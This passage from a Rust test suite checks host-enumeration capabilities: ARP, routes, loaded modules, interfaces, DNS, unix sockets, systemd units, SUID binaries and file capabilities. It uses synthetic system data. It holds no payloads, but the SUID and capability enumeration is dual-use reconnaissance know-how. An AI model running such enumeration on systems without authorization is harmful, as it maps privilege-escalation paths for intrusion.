        win_buf.extend_from_slice(&kind.to_le_bytes());
    };
    push_row(5, &[0x00, 0x0c, 0x29, 0x72, 0xce, 0xf5], 0x0e01a8c0, 3); // 192.168.1.14 dynamic
    push_row(0x11, &[0xff, 0xff, 0xff, 0xff, 0xff, 0xff], 0xff01a8c0, 4); // 192.168.1.255 static
    let win = parse_windows_arp_buffer(&win_buf);
    assert_eq!(win.len(), 2);
    assert_eq!(win[0].ip, "192.168.1.14");
    assert_eq!(win[0].mac, "00:0c:29:72:ce:f5");
    assert_eq!(win[0].interface, "ifindex:5");
    assert_eq!(win[0].state, "reachable");
    assert_eq!(win[0].source, "windows_arp");
    assert_eq!(win[1].ip, "192.168.1.255");
    assert_eq!(win[1].state, "static");
    assert_eq!(win[1].interface, "ifindex:17");

    let mut all = entries.clone();
    all.extend(win.clone());
    all.push(win[0].clone());
    let v = finalize_arp(
        "linux",
        vec!["proc_arp".into(), "windows_arp".into(), "proc_arp".into()],
        all,
        3,
    );
    assert_eq!(v["count"], 3);
    assert_eq!(v["truncated"], true);
    assert_eq!(v["sources"], serde_json::json!(["proc_arp", "windows_arp"]));
    assert_eq!(v["entries"][0]["source"], "proc_arp");
    assert_eq!(v["entries"][0]["ip"], "10.0.0.9");
    assert_eq!(v["entries"][1]["ip"], "172.28.96.1");
    assert_eq!(v["entries"][2]["source"], "windows_arp");
    let dedup = finalize_arp(
        "windows",
        vec!["windows_arp".into()],
        vec![win[0].clone(), win[0].clone()],
        10,
    );
    assert_eq!(dedup["count"], 1);
    assert_eq!(dedup["truncated"], false);
    let empty = finalize_arp("linux", vec![], Vec::<ArpEntry>::new(), 10);
    assert_eq!(empty["count"], 0);

    for bad in [
        serde_json::json!({"max_items":0}),
        serde_json::json!({"max_items":513}),
        serde_json::json!({"max_items":"many"}),
        serde_json::json!({"unknown":true}),
    ] {
        let err = ext_call("linux.arp_enum", bad.clone())
            .await
            .err()
            .expect("invalid params accepted");
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "params={bad}");
    }
    let st = ext_call("linux.arp_enum", serde_json::json!({"max_items":4}))
        .await
        .expect("arp_enum");
    assert!(ext_bool(&st, "supported"));
    assert_eq!(ext_str(&st, "os"), std::env::consts::OS);
    let count = ext_num(&st, "count");
    assert!(count <= 4.0, "count={count}");
    if cfg!(windows) {
        let has_source = match bc_field(&st, "sources") {
            prost_types::value::Kind::ListValue(list) => list.values.iter().any(|v| {
                matches!(v.kind.as_ref(), Some(prost_types::value::Kind::StringValue(s)) if s == "windows_arp")
            }),
            _ => false,
        };
        assert!(has_source, "windows arp_enum sources missing windows_arp");
    }
}

#[tokio::test]
async fn route_enum_parsers_and_capability() {
    use crate::capability::route::{
        finalize_routes, parse_proc_route, parse_windows_route_buffer, RouteEntry,
    };

    let proc_route = "Iface\tDestination\tGateway \tFlags\tRefCnt\tUse\tMetric\tMask\t\tMTU\tWindow\tIRTT\neth0\t00000000\t01601CAC\t0003\t0\t0\t0\t00000000\t0\t0\t0\neth0\t00601CAC\t00000000\t0001\t0\t0\t0\t00F0FFFF\t0\t0\t0\ndocker0\t000011AC\t00000000\t0001\t0\t0\t0\t0000FFFF\t0\t0\t0\nbad row\n";
    let routes = parse_proc_route(proc_route);
    assert_eq!(routes.len(), 3);
    assert_eq!(routes[0].destination, "0.0.0.0");
    assert_eq!(routes[0].gateway, "172.28.96.1");
    assert_eq!(routes[0].mask, "0.0.0.0");
    assert_eq!(routes[0].interface, "eth0");
    assert_eq!(routes[0].metric, 0);
    assert_eq!(routes[0].kind, "default");
    assert_eq!(routes[0].source, "proc_route");
    assert_eq!(routes[1].destination, "172.28.96.0");
    assert_eq!(routes[1].gateway, "0.0.0.0");
    assert_eq!(routes[1].mask, "255.255.240.0");
    assert_eq!(routes[1].kind, "direct");
    assert_eq!(routes[2].destination, "172.17.0.0");
    assert_eq!(routes[2].mask, "255.255.0.0");
    assert_eq!(routes[2].interface, "docker0");

    // Synthetic GetIpForwardTable buffer: 2 MIB_IPFORWARDROW entries (56 bytes each).
    let mut win_buf = Vec::new();
    win_buf.extend_from_slice(&2u32.to_le_bytes());
    let mut push_row = |dest: u32, mask: u32, next_hop: u32, if_index: u32, metric: u32| {
        let row: [u32; 14] = [
            dest, mask, 0, next_hop, if_index, 3, 3, 0, 0, metric, 0, 0, 0, 0,
        ];
        for v in row {
            win_buf.extend_from_slice(&v.to_le_bytes());
        }
    };
    push_row(0, 0, 0x01601CAC, 5, 25); // default via 172.28.96.1
    push_row(0x00601CAC, 0x00F0FFFF, 0, 5, 0); // 172.28.96.0/20 direct
    let win = parse_windows_route_buffer(&win_buf);
    assert_eq!(win.len(), 2);
    assert_eq!(win[0].destination, "0.0.0.0");
    assert_eq!(win[0].gateway, "172.28.96.1");
    assert_eq!(win[0].mask, "0.0.0.0");
    assert_eq!(win[0].interface, "ifindex:5");
    assert_eq!(win[0].metric, 25);
    assert_eq!(win[0].kind, "default");
    assert_eq!(win[0].source, "windows_routes");
    assert_eq!(win[1].destination, "172.28.96.0");
    assert_eq!(win[1].gateway, "0.0.0.0");
    assert_eq!(win[1].mask, "255.255.240.0");
    assert_eq!(win[1].kind, "direct");

    let mut all = routes.clone();
    all.extend(win.clone());
    all.push(win[0].clone());
    let v = finalize_routes(
        "linux",
        vec!["proc_route".into(), "windows_routes".into(), "proc_route".into()],
        all,
        3,
    );
    assert_eq!(v["count"], 3);
    assert_eq!(v["truncated"], true);
    assert_eq!(v["sources"], serde_json::json!(["proc_route", "windows_routes"]));
    assert_eq!(v["routes"][0]["source"], "proc_route");
    assert_eq!(v["routes"][0]["destination"], "0.0.0.0");
    assert_eq!(v["routes"][0]["gateway"], "172.28.96.1");
    let dedup = finalize_routes(
        "windows",
        vec!["windows_routes".into()],
        vec![win[0].clone(), win[0].clone()],
        10,
    );
    assert_eq!(dedup["count"], 1);
    assert_eq!(dedup["truncated"], false);
    let empty = finalize_routes("linux", vec![], Vec::<RouteEntry>::new(), 10);
    assert_eq!(empty["count"], 0);

    for bad in [
        serde_json::json!({"max_items":0}),
        serde_json::json!({"max_items":513}),
        serde_json::json!({"max_items":"many"}),
        serde_json::json!({"unknown":true}),
    ] {
        let err = ext_call("linux.route_enum", bad.clone())
            .await
            .err()
            .expect("invalid params accepted");
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "params={bad}");
    }
    let st = ext_call("linux.route_enum", serde_json::json!({"max_items":4}))
        .await
        .expect("route_enum");
    assert!(ext_bool(&st, "supported"));
    assert_eq!(ext_str(&st, "os"), std::env::consts::OS);
    let count = ext_num(&st, "count");
    assert!(count <= 4.0, "count={count}");
    if cfg!(windows) {
        let has_source = match bc_field(&st, "sources") {
            prost_types::value::Kind::ListValue(list) => list.values.iter().any(|v| {
                matches!(v.kind.as_ref(), Some(prost_types::value::Kind::StringValue(s)) if s == "windows_routes")
            }),
            _ => false,
        };
        assert!(has_source, "windows route_enum sources missing windows_routes");
    }
}

#[tokio::test]
async fn module_enum_parsers_and_capability() {
    use crate::capability::modules::{finalize_modules, parse_proc_maps, ModuleEntry};

    let maps = "7f0000000000-7f0000001000 r-xp 00000000 08:01 1234 /usr/lib/x86_64-linux-gnu/libc.so.6\n7f0000001000-7f0000002000 r--p 00001000 08:01 1234 /usr/lib/x86_64-linux-gnu/libc.so.6\n7ffd90000000-7ffd90021000 rw-p 00000000 00:00 0 [stack]\n7f0000200000-7f0000205000 r-xp 00000000 08:01 5678 /usr/bin/my app\n7f0000300000-7f0000301000 r--p 00000000 00:00 0 \n";
    let mods = parse_proc_maps(maps);
    assert_eq!(mods.len(), 2);
    // parse_proc_maps returns entries ordered by BTreeMap path.
    assert_eq!(mods[0].name, "my app");
    assert_eq!(mods[0].source, "proc_maps");
    assert_eq!(mods[0].path, "/usr/bin/my app");
    assert_eq!(mods[0].base_address, "0x7f0000200000");
    assert_eq!(mods[0].size_bytes, 0x5000);
    assert_eq!(mods[1].name, "libc.so.6");
    assert_eq!(mods[1].path, "/usr/lib/x86_64-linux-gnu/libc.so.6");
    assert_eq!(mods[1].base_address, "0x7f0000000000");
    assert_eq!(mods[1].size_bytes, 0x2000);

    let win = ModuleEntry {
        name: "ntdll.dll".into(),
        source: "windows_modules".into(),
        path: r"C:\Windows\SYSTEM32\ntdll.dll".into(),
        base_address: "0x7ffb00000000".into(),
        size_bytes: 2_000_000,
    };
    let mut all = mods.clone();
    all.push(win.clone());
    all.push(win.clone());
    let v = finalize_modules(
        "linux",
        1234,
        vec!["proc_maps".into(), "windows_modules".into(), "proc_maps".into()],
        all,
        2,
    );
    assert_eq!(v["count"], 2);
    assert_eq!(v["truncated"], true);
    assert_eq!(v["pid"], 1234);
    assert_eq!(v["sources"], serde_json::json!(["proc_maps", "windows_modules"]));
    assert_eq!(v["modules"][0]["name"], "libc.so.6");
    assert_eq!(v["modules"][1]["name"], "my app");
    let dedup = finalize_modules(
        "windows",
        42,
        vec!["windows_modules".into()],
        vec![win.clone(), win],
        10,
    );
    assert_eq!(dedup["count"], 1);
    assert_eq!(dedup["truncated"], false);
    assert_eq!(dedup["modules"][0]["name"], "ntdll.dll");
    assert_eq!(dedup["modules"][0]["size_bytes"], 2_000_000);

    for bad in [
        serde_json::json!({"max_items":0}),
        serde_json::json!({"max_items":513}),
        serde_json::json!({"max_items":"many"}),
        serde_json::json!({"pid":-1}),
        serde_json::json!({"pid":4294967296i64}),
        serde_json::json!({"pid":"self"}),
        serde_json::json!({"unknown":true}),
    ] {
        let err = ext_call("linux.module_enum", bad.clone())
            .await
            .err()
            .expect("invalid params accepted");
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "params={bad}");
    }
    let st = ext_call("linux.module_enum", serde_json::json!({"pid":0,"max_items":4}))
        .await
        .expect("module_enum");
    assert!(ext_bool(&st, "supported"));
    assert_eq!(ext_str(&st, "os"), std::env::consts::OS);
    let count = ext_num(&st, "count");
    assert!(count <= 4.0, "count={count}");
    assert!(count >= 1.0, "module_enum returned no modules");
    let want_source = if cfg!(windows) { "windows_modules" } else { "proc_maps" };
    let has_source = match bc_field(&st, "sources") {
        prost_types::value::Kind::ListValue(list) => list.values.iter().any(|v| {
            matches!(v.kind.as_ref(), Some(prost_types::value::Kind::StringValue(s)) if s == want_source)
        }),
        _ => false,
    };
    assert!(has_source, "module_enum sources missing {want_source}");
}

#[tokio::test]
async fn interface_enum_parsers_and_capability() {
    use crate::capability::interface::{
        finalize_interfaces, prefix_len_v4_mask_bytes, prefix_len_v6_bytes, InterfaceEntry,
    };

    assert_eq!(prefix_len_v4_mask_bytes([255, 255, 240, 0]), 20);
    assert_eq!(prefix_len_v4_mask_bytes([0, 0, 0, 0]), 0);
    assert_eq!(prefix_len_v4_mask_bytes([255, 255, 255, 255]), 32);
    assert_eq!(
        prefix_len_v6_bytes([0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0, 0, 0, 0, 0, 0, 0, 0]),
        64
    );

    let eth0 = InterfaceEntry {
        name: "eth0".into(),
        mac: "00:15:5d:35:d0:1c".into(),
        mtu: 1500,
        state: "up".into(),
        loopback: false,
        addresses: vec![
            "172.28.96.10/20".into(),
            "fe80::215:5dff:fe35:d01c/64".into(),
            "172.28.96.10/20".into(),
        ],
    };
    let lo = InterfaceEntry {
        name: "lo".into(),
        mac: String::new(),
        mtu: 65536,
        state: "up".into(),
        loopback: true,
        addresses: vec!["127.0.0.1/8".into(), "::1/128".into()],
    };
    let mut all = vec![eth0.clone(), lo.clone(), eth0.clone()];
    let v = finalize_interfaces(
        "linux",
        vec!["getifaddrs".into(), "getifaddrs".into()],
        all.split_off(0),
        2,
    );
    assert_eq!(v["count"], 2);
    assert_eq!(v["truncated"], false);
    assert_eq!(v["sources"], serde_json::json!(["getifaddrs"]));
    assert_eq!(v["interfaces"][0]["name"], "eth0");
    assert_eq!(v["interfaces"][1]["name"], "lo");
    assert_eq!(v["interfaces"][1]["loopback"], true);
    assert_eq!(v["interfaces"][0]["addresses"], serde_json::json!(["172.28.96.10/20", "fe80::215:5dff:fe35:d01c/64"]));
    let trunc = finalize_interfaces(
        "linux",
        vec!["getifaddrs".into()],
        vec![eth0, lo],
        1,
    );
    assert_eq!(trunc["count"], 1);
    assert_eq!(trunc["truncated"], true);

    for bad in [
        serde_json::json!({"max_items":0}),
        serde_json::json!({"max_items":513}),
        serde_json::json!({"max_items":"many"}),
        serde_json::json!({"unknown":true}),
    ] {
        let err = ext_call("linux.interface_enum", bad.clone())
            .await
            .err()
            .expect("invalid params accepted");
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "params={bad}");
    }
    let st = ext_call("linux.interface_enum", serde_json::json!({"max_items":4}))
        .await
        .expect("interface_enum");
    if cfg!(target_os = "linux") {
        assert!(ext_bool(&st, "supported"));
        assert_eq!(ext_str(&st, "os"), "linux");
        let count = ext_num(&st, "count");
        assert!(count >= 1.0 && count <= 4.0, "count={count}");
        let has_source = match bc_field(&st, "sources") {
            prost_types::value::Kind::ListValue(list) => list.values.iter().any(|v| {
                matches!(v.kind.as_ref(), Some(prost_types::value::Kind::StringValue(s)) if s == "getifaddrs")
            }),
            _ => false,
        };
        assert!(has_source, "interface_enum sources missing getifaddrs");
    } else {
        assert_eq!(ext_bool(&st, "supported"), false);
    }
}

#[tokio::test]
async fn dns_enum_parsers_and_capability() {
    use crate::capability::dns::{
        finalize_dns, parse_hosts_file, parse_nameserver_list, parse_resolv_conf, HostEntry,
    };

    let resolv = "# comment\nnameserver 172.28.96.1\nnameserver 8.8.8.8 # trailing\nnameserver 2001:db8::53\nsearch corp.example  lab.example\ndomain fallback.example\noptions ndots:5 rotate\nnameserver not-an-ip\n";
    let (ns, sd, opt) = parse_resolv_conf(resolv);
    assert_eq!(ns, vec!["172.28.96.1", "2001:db8::53", "8.8.8.8"]);
    assert_eq!(sd, vec!["corp.example", "fallback.example", "lab.example"]);
    assert_eq!(opt, vec!["ndots:5", "rotate"]);
    assert_eq!(
        parse_nameserver_list("1.1.1.1, 8.8.8.8 ; 2001:db8::1"),
        vec!["1.1.1.1", "8.8.8.8", "2001:db8::1"]
    );

    let hosts_text = "# hosts file\n127.0.0.1 localhost localhost.localdomain # loop\n::1 ip6-localhost ip6-loopback\n192.168.1.10 app.local App\nnot-an-ip should.skip\n";
    let hosts = parse_hosts_file(hosts_text);
    assert_eq!(hosts.len(), 3);
    assert_eq!(hosts[0].ip, "127.0.0.1");
    assert_eq!(hosts[0].hostnames, vec!["localhost", "localhost.localdomain"]);
    assert_eq!(hosts[0].source, "hosts_file");
    assert_eq!(hosts[1].ip, "::1");
    assert_eq!(hosts[1].hostnames, vec!["ip6-localhost", "ip6-loopback"]);
    assert_eq!(hosts[2].ip, "192.168.1.10");
    assert_eq!(hosts[2].hostnames, vec!["app.local", "app"]);

    let win_host = HostEntry {
        ip: "10.0.0.5".into(),
        hostnames: vec!["win.local".into()],
        source: "windows_hosts".into(),
    };
    let mut all = hosts.clone();
    all.push(win_host.clone());
    all.push(win_host.clone());
    let v = finalize_dns(
        "linux",
        vec!["resolv_conf".into(), "hosts_file".into(), "resolv_conf".into()],
        ns.clone(),
        sd.clone(),
        opt.clone(),
        all,
        2,
    );
    assert_eq!(v["count"], 2);
    assert_eq!(v["truncated"], true);
    assert_eq!(v["sources"], serde_json::json!(["hosts_file", "resolv_conf"]));
    assert_eq!(v["nameservers"], serde_json::json!(["172.28.96.1", "2001:db8::53"]));
    assert_eq!(v["hosts"][0]["ip"], "127.0.0.1");
    assert_eq!(v["hosts"][1]["ip"], "192.168.1.10");
    let dedup = finalize_dns(
        "windows",
        vec!["windows_hosts".into()],
        vec![],
        vec![],
        vec![],
        vec![win_host.clone(), win_host],
        10,
    );
    assert_eq!(dedup["count"], 1);
    assert_eq!(dedup["truncated"], false);

    for bad in [
        serde_json::json!({"max_items":0}),
        serde_json::json!({"max_items":513}),
        serde_json::json!({"max_items":"many"}),
        serde_json::json!({"unknown":true}),
    ] {
        let err = ext_call("linux.dns_enum", bad.clone())
            .await
            .err()
            .expect("invalid params accepted");
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "params={bad}");
    }
    let st = ext_call("linux.dns_enum", serde_json::json!({"max_items":4}))
        .await
        .expect("dns_enum");
    assert!(ext_bool(&st, "supported"));
    assert_eq!(ext_str(&st, "os"), std::env::consts::OS);
    let count = ext_num(&st, "count");
    assert!(count <= 4.0, "count={count}");
    let has_source = match bc_field(&st, "sources") {
        prost_types::value::Kind::ListValue(list) => list.values.iter().any(|v| {
            matches!(v.kind.as_ref(), Some(prost_types::value::Kind::StringValue(s)) if s == "hosts_file")
        }),
        _ => false,
    };
    assert!(has_source, "dns_enum sources missing hosts_file");
}

#[tokio::test]
async fn unix_socket_enum_parsers_and_capability() {
    use crate::capability::unix_socket::{
        finalize_unix_sockets, parse_proc_net_unix, UnixSocketEntry,
    };

    let sample = "Num       RefCount Protocol Flags    Type St Inode Path\n0000000000000000: 00000003 00000000 00000000 0001 03  6565 /run/systemd/journal/stdout\n0000000000000000: 00000002 00000000 00010000 0001 01  1067 /run/WSL/1_interop\n0000000000000000: 00000002 00000000 00000000 0002 01  8494 @abstract.sock\n0000000000000000: 00000002 00000000 00000000 0002 01   538\n0000000000000000: 00000002 00000000 00010000 0005 01  2703 /mnt/wslg/weston-notify.sock\n";
    let socks = parse_proc_net_unix(sample);
    assert_eq!(socks.len(), 4);
    assert_eq!(socks[0].path, "/run/systemd/journal/stdout");
    assert_eq!(socks[0].kind, "stream");
    assert_eq!(socks[0].state, "0x03");
    assert_eq!(socks[0].flags, "0x00000000");
    assert_eq!(socks[0].refcount, 3);
    assert_eq!(socks[0].inode, 6565);
    assert_eq!(socks[0].source, "proc_net_unix");
    assert_eq!(socks[1].path, "/run/WSL/1_interop");
    assert_eq!(socks[1].flags, "0x00010000");
    assert_eq!(socks[1].state, "0x01");
    assert_eq!(socks[2].path, "@abstract.sock");
    assert_eq!(socks[2].kind, "dgram");
    assert_eq!(socks[3].path, "/mnt/wslg/weston-notify.sock");
    assert_eq!(socks[3].kind, "seqpacket");

    let extra = UnixSocketEntry {
        path: "/tmp/extra.sock".into(),
        kind: "stream".into(),
        state: "0x01".into(),
        flags: "0x00010000".into(),
        refcount: 2,
        inode: 9999,
        source: "proc_net_unix".into(),
    };
    let mut all = socks.clone();
    all.push(extra.clone());
    all.push(extra.clone());
    let v = finalize_unix_sockets(
        "linux",
        vec!["proc_net_unix".into(), "proc_net_unix".into()],
        all,
        3,
    );
    assert_eq!(v["count"], 3);
    assert_eq!(v["truncated"], true);
    assert_eq!(v["sources"], serde_json::json!(["proc_net_unix"]));
    // Sorted by path: "/mnt/..." < "/run/WSL/..." < "/run/systemd/..."
    assert_eq!(v["sockets"][0]["path"], "/mnt/wslg/weston-notify.sock");
    assert_eq!(v["sockets"][1]["path"], "/run/WSL/1_interop");
    assert_eq!(v["sockets"][2]["path"], "/run/systemd/journal/stdout");
    let dedup = finalize_unix_sockets(
        "linux",
        vec!["proc_net_unix".into()],
        vec![extra.clone(), extra],
        10,
    );
    assert_eq!(dedup["count"], 1);
    assert_eq!(dedup["truncated"], false);

    for bad in [
        serde_json::json!({"max_items":0}),
        serde_json::json!({"max_items":513}),
        serde_json::json!({"max_items":"many"}),
        serde_json::json!({"unknown":true}),
    ] {
        let err = ext_call("linux.unix_socket_enum", bad.clone())
            .await
            .err()
            .expect("invalid params accepted");
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "params={bad}");
    }
    let st = ext_call("linux.unix_socket_enum", serde_json::json!({"max_items":4}))
        .await
        .expect("unix_socket_enum");
    if cfg!(target_os = "linux") {
        assert!(ext_bool(&st, "supported"));
        assert_eq!(ext_str(&st, "os"), "linux");
        let count = ext_num(&st, "count");
        assert!(count <= 4.0, "count={count}");
        let has_source = match bc_field(&st, "sources") {
            prost_types::value::Kind::ListValue(list) => list.values.iter().any(|v| {
                matches!(v.kind.as_ref(), Some(prost_types::value::Kind::StringValue(s)) if s == "proc_net_unix")
            }),
            _ => false,
        };
        assert!(has_source, "unix_socket_enum sources missing proc_net_unix");
    } else {
        assert_eq!(ext_bool(&st, "supported"), false);
    }
}

#[tokio::test]
async fn systemd_unit_enum_parsers_and_capability() {
    use crate::capability::systemd::{
        finalize_systemd_units, parse_unit_text, SystemdUnit,
    };

    let unit = "[Unit]\nDescription=OpenSSH server daemon\nAfter=network.target\n# comment\n\n[Service]\nType=notify\nExecStart=/usr/sbin/sshd -D $SSHD_OPTS\nExecStart=/usr/sbin/sshd -T\nUser=root\nEnvironment=FOO=bar \\\n  BAZ=qux\n\n[Install]\nWantedBy=multi-user.target\nRequiredBy=ssh.service\n";
    let fields = parse_unit_text(unit);
    assert_eq!(fields.description, "OpenSSH server daemon");
    assert_eq!(fields.exec_start, "/usr/sbin/sshd -D $SSHD_OPTS ; /usr/sbin/sshd -T");
    assert_eq!(fields.user, "root");
    assert_eq!(fields.wanted_by, "multi-user.target ssh.service");

    let mk = |name: &str, source: &str, kind: &str, desc: &str| SystemdUnit {
        name: name.into(),
        source: source.into(),
        kind: kind.into(),
        path: format!("/{}/{}.{}", source, name, kind),
        description: desc.into(),
        exec_start: format!("/usr/bin/{}", name),
        user: "root".into(),
        wanted_by: "multi-user.target".into(),
    };
    let a = mk("alpha", "usr_lib", "service", "Alpha");
    let b = mk("beta", "usr_lib", "timer", "Beta");
    let c = mk("gamma", "etc", "service", "Gamma");
    let mut all = vec![a.clone(), b.clone(), c.clone(), a.clone()];
    let v = finalize_systemd_units(
        "linux",
        vec!["usr_lib".into(), "etc".into(), "usr_lib".into()],
        all.split_off(0),
        2,
    );
    assert_eq!(v["count"], 2);
    assert_eq!(v["truncated"], true);
    assert_eq!(v["sources"], serde_json::json!(["etc", "usr_lib"]));
    assert_eq!(v["units"][0]["name"], "gamma");
    assert_eq!(v["units"][0]["source"], "etc");
    assert_eq!(v["units"][1]["name"], "alpha");
    let dedup = finalize_systemd_units(
        "linux",
        vec!["usr_lib".into()],
        vec![a.clone(), a],
        10,
    );
    assert_eq!(dedup["count"], 1);
    assert_eq!(dedup["truncated"], false);

    for bad in [
        serde_json::json!({"max_items":0}),
        serde_json::json!({"max_items":513}),
        serde_json::json!({"max_items":"many"}),
        serde_json::json!({"unknown":true}),
    ] {
        let err = ext_call("linux.systemd_unit_enum", bad.clone())
            .await
            .err()
            .expect("invalid params accepted");
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "params={bad}");
    }
    let st = ext_call("linux.systemd_unit_enum", serde_json::json!({"max_items":4}))
        .await
        .expect("systemd_unit_enum");
    if cfg!(target_os = "linux") {
        assert!(ext_bool(&st, "supported"));
        assert_eq!(ext_str(&st, "os"), "linux");
        let count = ext_num(&st, "count");
        assert!(count <= 4.0, "count={count}");
    } else {
        assert_eq!(ext_bool(&st, "supported"), false);
    }
}

#[tokio::test]
async fn suid_enum_parsers_and_capability() {
    use crate::capability::suid::{
        finalize_suid_entries, parse_id_names, SuidEntry,
    };

    let passwd = "root:x:0:0:root:/root:/bin/sh\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\n# comment\nbroken\n";
    let owners = parse_id_names(passwd);
    assert_eq!(owners.get(&0).map(String::as_str), Some("root"));
    assert_eq!(owners.get(&33).map(String::as_str), Some("www-data"));
    assert_eq!(owners.len(), 2);
    let groups = parse_id_names("root:x:0:\nadm:x:4:syslog\n");
    assert_eq!(groups.get(&4).map(String::as_str), Some("adm"));

    let passwd_entry = SuidEntry {
        path: "/usr/bin/passwd".into(),
        source: "usr_bin".into(),
        setuid: true,
        setgid: false,
        owner: "root".into(),
        group: "root".into(),
        uid: 0,
        gid: 0,
        mode: "4755".into(),
        size_bytes: 68208,
    };
    let su_entry = SuidEntry {
        path: "/usr/bin/su".into(),
        source: "usr_bin".into(),
        setuid: true,
        setgid: false,
        owner: "root".into(),
        group: "root".into(),
        uid: 0,
        gid: 0,
        mode: "4755".into(),
        size_bytes: 55656,
    };
    let mount_entry = SuidEntry {
        path: "/usr/sbin/mount".into(),
        source: "usr_sbin".into(),
        setuid: true,
        setgid: true,
        owner: "root".into(),
        group: "root".into(),
        uid: 0,
        gid: 0,
        mode: "6755".into(),
        size_bytes: 43912,
    };
    let all = vec![
        mount_entry.clone(),
        su_entry.clone(),
        passwd_entry.clone(),
        passwd_entry.clone(),
    ];
    let v = finalize_suid_entries(
        "linux",
        vec!["usr_sbin".into(), "usr_bin".into(), "usr_bin".into()],
        all.clone(),
        2,
    );
    assert_eq!(v["count"], 2);
    assert_eq!(v["truncated"], true);
    assert_eq!(v["sources"], serde_json::json!(["usr_bin", "usr_sbin"]));
    assert_eq!(v["entries"][0]["path"], "/usr/bin/passwd");
    assert_eq!(v["entries"][0]["mode"], "4755");
    assert_eq!(v["entries"][0]["setuid"], true);
    assert_eq!(v["entries"][0]["setgid"], false);
    assert_eq!(v["entries"][1]["path"], "/usr/bin/su");
    assert_eq!(v["entries"][1]["size_bytes"], 55656);

    let dedup = finalize_suid_entries(
        "linux",
        vec!["usr_bin".into()],
        vec![passwd_entry.clone(), passwd_entry],
        10,
    );
    assert_eq!(dedup["count"], 1);
    assert_eq!(dedup["truncated"], false);

    for bad in [
        serde_json::json!({"max_items":0}),
        serde_json::json!({"max_items":513}),
        serde_json::json!({"max_items":"many"}),
        serde_json::json!({"unknown":true}),
    ] {
        let err = ext_call("linux.suid_enum", bad.clone())
            .await
            .err()
            .expect("invalid params accepted");
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "params={bad}");
    }
    let st = ext_call("linux.suid_enum", serde_json::json!({"max_items":8}))
        .await
        .expect("suid_enum");
    if cfg!(target_os = "linux") {
        assert!(ext_bool(&st, "supported"));
        assert_eq!(ext_str(&st, "os"), "linux");
        let count = ext_num(&st, "count");
        assert!(count <= 8.0, "count={count}");
    } else {
        assert_eq!(ext_bool(&st, "supported"), false);
    }
}

#[tokio::test]
async fn file_cap_enum_parsers_and_capability() {
    use crate::capability::file_cap::{
        decode_cap_bits, entry_from_xattr, finalize_file_cap_entries, parse_file_cap_xattr,
    };

    // Revision 1: effective flag + CAP_NET_BIND_SERVICE(10) + CAP_NET_RAW(13).
    let mut x1 = Vec::new();
    x1.extend_from_slice(&0x0100_0001u32.to_le_bytes());
    x1.extend_from_slice(&((1u32 << 10) | (1u32 << 13)).to_le_bytes());
    x1.extend_from_slice(&0u32.to_le_bytes());
    let p1 = parse_file_cap_xattr(&x1).expect("rev1 xattr");
    assert_eq!(p1.permitted, (1 << 10) | (1 << 13));
    assert_eq!(p1.inheritable, 0);
    assert!(p1.effective);
    assert_eq!(p1.root_id, 0);
    assert_eq!(
        decode_cap_bits(p1.permitted),
        vec!["cap_net_bind_service".to_string(), "cap_net_raw".to_string()]
    );
    let ping = entry_from_xattr("/usr/bin/ping", "usr_bin", &x1).expect("entry");
    assert_eq!(ping.capabilities, vec!["cap_net_bind_service", "cap_net_raw"]);
    assert!(ping.effective);
    assert_eq!(ping.raw, hex::encode(&x1));

    // Revision 2: 64-bit capability word; CAP_BPF(39) permitted, CAP_SETUID(7) inheritable.
    let mut x2 = Vec::new();
    x2.extend_from_slice(&0x0200_0000u32.to_le_bytes());
    x2.extend_from_slice(&0u32.to_le_bytes());
    x2.extend_from_slice(&(1u32 << 7).to_le_bytes());
    x2.extend_from_slice(&(1u32 << 7).to_le_bytes()); // bit 32+7 = 39
    x2.extend_from_slice(&0u32.to_le_bytes());
    let p2 = parse_file_cap_xattr(&x2).expect("rev2 xattr");
    assert!(!p2.effective);
    assert_eq!(decode_cap_bits(p2.permitted), vec!["cap_bpf".to_string()]);
    assert_eq!(decode_cap_bits(p2.inheritable), vec!["cap_setuid".to_string()]);

    // Revision 3: rootid field + unknown high bits encoded as cap_<n>.
    let mut x3 = Vec::new();
    x3.extend_from_slice(&0x0300_0001u32.to_le_bytes());
    x3.extend_from_slice(&1u32.to_le_bytes()); // CAP_CHOWN
    x3.extend_from_slice(&0u32.to_le_bytes());
    x3.extend_from_slice(&(1u32 << 30).to_le_bytes()); // bit 32+30 = 62 -> cap_62
    x3.extend_from_slice(&0u32.to_le_bytes());
    x3.extend_from_slice(&1000u32.to_le_bytes());
    let p3 = parse_file_cap_xattr(&x3).expect("rev3 xattr");
    assert!(p3.effective);
    assert_eq!(p3.root_id, 1000);
    assert_eq!(decode_cap_bits(p3.permitted), vec!["cap_chown".to_string(), "cap_62".to_string()]);

    // Malformed shapes are rejected.
    assert!(parse_file_cap_xattr(&[]).is_none());
    assert!(parse_file_cap_xattr(&x1[..11]).is_none());
    let mut bad_rev = x1.clone();
    bad_rev[3] = 0x04;
    assert!(parse_file_cap_xattr(&bad_rev).is_none());
    let mut bad_flag = x1.clone();
    bad_flag[0] |= 0x02;
    assert!(parse_file_cap_xattr(&bad_flag).is_none());
    assert!(parse_file_cap_xattr(&x2[..12]).is_none());
    assert!(parse_file_cap_xattr(&x3[..20]).is_none());

    let suidish = entry_from_xattr("/usr/bin/sudo", "usr_bin", &x3).expect("entry3");
    let dup = ping.clone();
    let v = finalize_file_cap_entries(
        "linux",
        vec!["usr_sbin".into(), "usr_bin".into(), "usr_bin".into()],
        vec![suidish, ping.clone(), dup],
        1,
    );
    assert_eq!(v["count"], 1);
    assert_eq!(v["truncated"], true);
    assert_eq!(v["sources"], serde_json::json!(["usr_bin", "usr_sbin"]));
    assert_eq!(v["entries"][0]["path"], "/usr/bin/ping");
    assert_eq!(v["entries"][0]["capabilities"], serde_json::json!(["cap_net_bind_service", "cap_net_raw"]));
    assert_eq!(v["entries"][0]["effective"], true);
    let dedup = finalize_file_cap_entries(
        "linux",
        vec!["usr_bin".into()],
        vec![ping.clone(), ping],
        10,
    );
